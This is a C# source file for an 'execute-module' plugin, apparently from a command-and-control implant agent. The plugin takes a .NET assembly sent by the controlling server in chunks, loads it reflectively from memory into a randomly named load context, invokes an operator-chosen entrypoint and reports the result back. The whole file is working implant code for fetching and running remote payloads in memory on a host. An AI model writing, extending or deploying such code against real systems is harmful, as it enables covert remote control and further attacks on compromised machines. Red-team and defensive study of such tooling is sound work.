using Agent.Interfaces;
using Agent.Models;
using Agent.Utilities;
using execute_module;
using System.Collections.Concurrent;
using System.Reflection;
using System.Runtime.Loader;
using System.Text.Json;
using System.Text.Json.Serialization;

namespace Agent
{
    internal sealed class ExecuteModuleOutput
    {
        [JsonPropertyName("module")]
        public string Module { get; set; } = string.Empty;

        [JsonPropertyName("entrypoint")]
        public string Entrypoint { get; set; } = string.Empty;

        [JsonPropertyName("executed")]
        public bool Executed { get; set; }

        [JsonPropertyName("error")]
        [JsonIgnore(Condition = JsonIgnoreCondition.WhenWritingNull)]
        public string? Error { get; set; }
    }

    [JsonSourceGenerationOptions(WriteIndented = false)]
    [JsonSerializable(typeof(ExecuteModuleOutput))]
    internal partial class ExecuteModuleJsonContext : JsonSerializerContext
    {
    }

    internal sealed class ModuleUploadState : IDisposable
    {
        private bool _disposed;
        public object SyncLock { get; } = new();
        public ServerUploadJob Job { get; }
        public ExecModuleArgs Args { get; }
        public MemoryStream? Buffer { get; private set; }
        public CancellationTokenRegistration CancelRegistration { get; set; }

        public ModuleUploadState(ServerUploadJob job, ExecModuleArgs args)
        {
            Job = job;
            Args = args;
            Buffer = new MemoryStream();
        }

        public void CloseBuffer()
        {
            lock (SyncLock)
            {
                Buffer?.Dispose();
                Buffer = null;
            }
        }

        public void Dispose()
        {
            lock (SyncLock)
            {
                if (_disposed)
                {
                    return;
                }

                _disposed = true;
                CancelRegistration.Dispose();
                Buffer?.Dispose();
                Buffer = null;
            }
        }
    }

    public class Plugin : IFilePlugin
    {
        public string Name => "execute-module";
        private readonly IMessageManager messageManager;
        private readonly IAgentConfig config;
        private readonly AssemblyLoadContext assemblyLoadContext = new AssemblyLoadContext(Misc.RandomString(10));
        private readonly ConcurrentDictionary<string, AthenaModule> modules = new();
        private readonly ConcurrentDictionary<string, ModuleUploadState> uploadStates = new();

        public Plugin(IMessageManager messageManager, IAgentConfig config, ILogger logger, ITokenManager tokenManager, ISpawner spawner, IPythonManager pythonManager)
        {
            this.messageManager = messageManager;
            this.config = config;
        }

        public Task Execute(ServerJob job)
        {
            ExecModuleArgs? args;
            try
            {
                args = WireJson.Deserialize<ExecModuleArgs>(job.task.parameters);
            }
            catch (Exception e)
            {
                messageManager.WriteError(job.task.id, $"Failed to parse args: {e.Message}", "invalid_arguments");
                return Task.CompletedTask;
            }

            if (args is null || string.IsNullOrEmpty(args.name))
            {
                messageManager.WriteError(job.task.id, "Failed to parse args.", "invalid_arguments");
                return Task.CompletedTask;
            }

            if (string.IsNullOrEmpty(args.file))
            {
                if (!this.modules.TryGetValue(args.name, out var loadedMod))
                {
                    messageManager.WriteError(job.task.id, "Module not loaded.", "module_not_loaded");
                    return Task.CompletedTask;
                }

                string entrypoint = string.IsNullOrEmpty(args.entrypoint)
                    ? loadedMod.entrypoint
                    : args.entrypoint;

                var (executed, error) = this.ExecuteModule(loadedMod, entrypoint, job.task.id, args);
                if (!executed)
                {
                    messageManager.WriteError(job.task.id, error ?? "Failed to execute module.", "execution_error");
                    return Task.CompletedTask;
                }

                messageManager.WriteJson(
                    job.task.id,
                    new ExecuteModuleOutput
                    {
                        Module = args.name,
                        Entrypoint = entrypoint,
                        Executed = true,
                    },
                    ExecuteModuleJsonContext.Default.ExecuteModuleOutput,
                    MessageManagerExtensions.CreateEventMap("ac", $"Executed module {args.name}.{entrypoint}"));
                return Task.CompletedTask;
            }

            var uploadJob = new ServerUploadJob(job, config.chunk_size)
            {
                file_id = args.file,
                chunk_num = 1,
            };

            var state = new ModuleUploadState(uploadJob, args);
            if (!uploadStates.TryAdd(job.task.id, state))
            {
                state.Dispose();
                messageManager.WriteError(job.task.id, "Failed to add job to tracker", "tracker_error");
                return Task.CompletedTask;
            }

            state.CancelRegistration = uploadJob.cancellationtokensource.Token.Register(state.CloseBuffer);

            messageManager.AddTaskResponse(new UploadTaskResponse
            {
                task_id = job.task.id,
                upload = new UploadTaskResponseData
                {
                    chunk_size = uploadJob.chunk_size,
                    chunk_num = uploadJob.chunk_num,
                    file_id = uploadJob.file_id,
                    full_path = string.Empty,
                },
                user_output = string.Empty,
            });

            return Task.CompletedTask;
        }

        public Task HandleNextMessage(ServerTaskingResponse response)
        {
            if (!uploadStates.TryGetValue(response.task_id, out ModuleUploadState? state))
            {
                messageManager.WriteError(response.task_id, "Failed to get job", "job_not_found");
                return Task.CompletedTask;
            }

            bool shouldComplete;
            UploadTaskResponse? ur;
            byte[]? completedBytes;

            lock (state.SyncLock)
            {
                (ur, completedBytes, shouldComplete) = ProcessChunkLocked(state, response);
            }

            if (completedBytes is not null)
            {
                string moduleName = state.Args.name;
                string entrypoint = state.Args.entrypoint ?? string.Empty;
                var mod = new AthenaModule
                {
                    name = moduleName,
                    entrypoint = entrypoint,
                    fContent = completedBytes,
                };
                this.modules[moduleName] = mod;

                var (executed, error) = this.ExecuteModule(mod, entrypoint, response.task_id, state.Args);
                string statusJson = JsonSerializer.Serialize(
                    new ExecuteModuleOutput
                    {
                        Module = moduleName,
                        Entrypoint = entrypoint,
                        Executed = executed,
                        Error = executed ? null : (error ?? "Failed to execute module."),
                    },
                    ExecuteModuleJsonContext.Default.ExecuteModuleOutput);

                ur = new UploadTaskResponse
                {
                    task_id = response.task_id,
                    upload = new UploadTaskResponseData
                    {
                        file_id = state.Job.file_id,
                        full_path = state.Job.path,
                    },
                    user_output = statusJson,
                    status = executed ? string.Empty : "error",
                    completed = true,
                    process_response = executed
                        ? MessageManagerExtensions.CreateEventMap("ac", $"Loaded and executed module {moduleName}.{entrypoint}")
                        : null!,
                };
                CompleteUploadJob(response.task_id);
            }
            else if (shouldComplete)
            {
                CompleteUploadJob(response.task_id);
            }

            if (ur is not null)
            {
                messageManager.AddTaskResponse(ur);
            }

            return Task.CompletedTask;
        }

        private (UploadTaskResponse? Response, byte[]? CompletedBytes, bool ShouldComplete) ProcessChunkLocked(
            ModuleUploadState state,
            ServerTaskingResponse response)
        {
            ServerUploadJob uploadJob = state.Job;

            if (uploadJob.cancellationtokensource.IsCancellationRequested)
            {
                messageManager.WriteError(response.task_id, "Cancellation Requested", "cancelled");
                return (null, null, true);
            }

            int totalChunks = uploadJob.total_chunks;
            UploadChunkValidation validation = FileTransferHelper.ValidateUploadChunk(
                response,
                uploadJob.chunk_num,
                ref totalChunks);
            uploadJob.total_chunks = totalChunks;

            if (validation.Status == UploadChunkStatus.Duplicate)
            {
                return (BuildNextChunkRequest(response.task_id, uploadJob, uploadJob.chunk_num - 1), null, false);
            }

            if (validation.Status == UploadChunkStatus.Error)
            {
                messageManager.WriteError(response.task_id, validation.ErrorMessage, validation.ErrorCode);
                return (null, null, true);
            }

            if (validation.Bytes.Length == 0)
            {
                messageManager.WriteError(response.task_id, "Failed to process message.", "chunk_processing_failed");
                return (null, null, true);
            }

            state.Buffer!.Write(validation.Bytes, 0, validation.Bytes.Length);

            int completedChunk = uploadJob.chunk_num;
            uploadJob.chunk_num++;

            if (completedChunk == uploadJob.total_chunks)
            {
                return (null, state.Buffer.ToArray(), true);
            }

            return (BuildNextChunkRequest(response.task_id, uploadJob, completedChunk), null, false);
        }

        private static UploadTaskResponse BuildNextChunkRequest(string taskId, ServerUploadJob uploadJob, int completedChunk)
        {
            return new UploadTaskResponse
            {
                task_id = taskId,
                status = $"Processed {completedChunk}/{uploadJob.total_chunks}",
                upload = new UploadTaskResponseData
                {
                    chunk_num = uploadJob.chunk_num,
                    file_id = uploadJob.file_id,
                    chunk_size = uploadJob.chunk_size,
                    full_path = uploadJob.path,
                },
            };
        }

        private (bool Executed, string? Error) ExecuteModule(AthenaModule mod, string entrypoint, string task_id, ExecModuleArgs taskArgs)
        {
            try
            {
                if (mod.asm is null)
                {
                    if (mod.fContent.Length == 0)
                    {
                        return (false, "Module content is empty.");
                    }

                    using var ms = new MemoryStream(mod.fContent, writable: false);
                    mod.asm = assemblyLoadContext.LoadFromStream(ms);
                }

                MethodInfo? method = FindMethodInNamespace(mod.asm, entrypoint);
                if (method is null)
                {
                    return (false, $"Entrypoint '{entrypoint}' not found.");
                }

                method.Invoke(null, new object[] { task_id, taskArgs.GetArgs(), messageManager });
                return (true, null);
            }
            catch (Exception e)
            {
                return (false, e.ToString());
            }
        }

        private void CompleteUploadJob(string task_id)
        {
            if (uploadStates.TryRemove(task_id, out ModuleUploadState? state))
            {
                state.Dispose();
            }

            this.messageManager.CompleteJob(task_id);
        }

        private static MethodInfo? FindMethodInNamespace(Assembly assembly, string methodName)
        {
            foreach (Type type in assembly.GetTypes())
            {
                foreach (var method in type.GetMethods())
                {
                    if (method.Name.Contains(methodName))
                    {
                        return type.GetMethod(method.Name, BindingFlags.Public | BindingFlags.Static);
                    }
                }
            }
            return null;
        }
    }
}
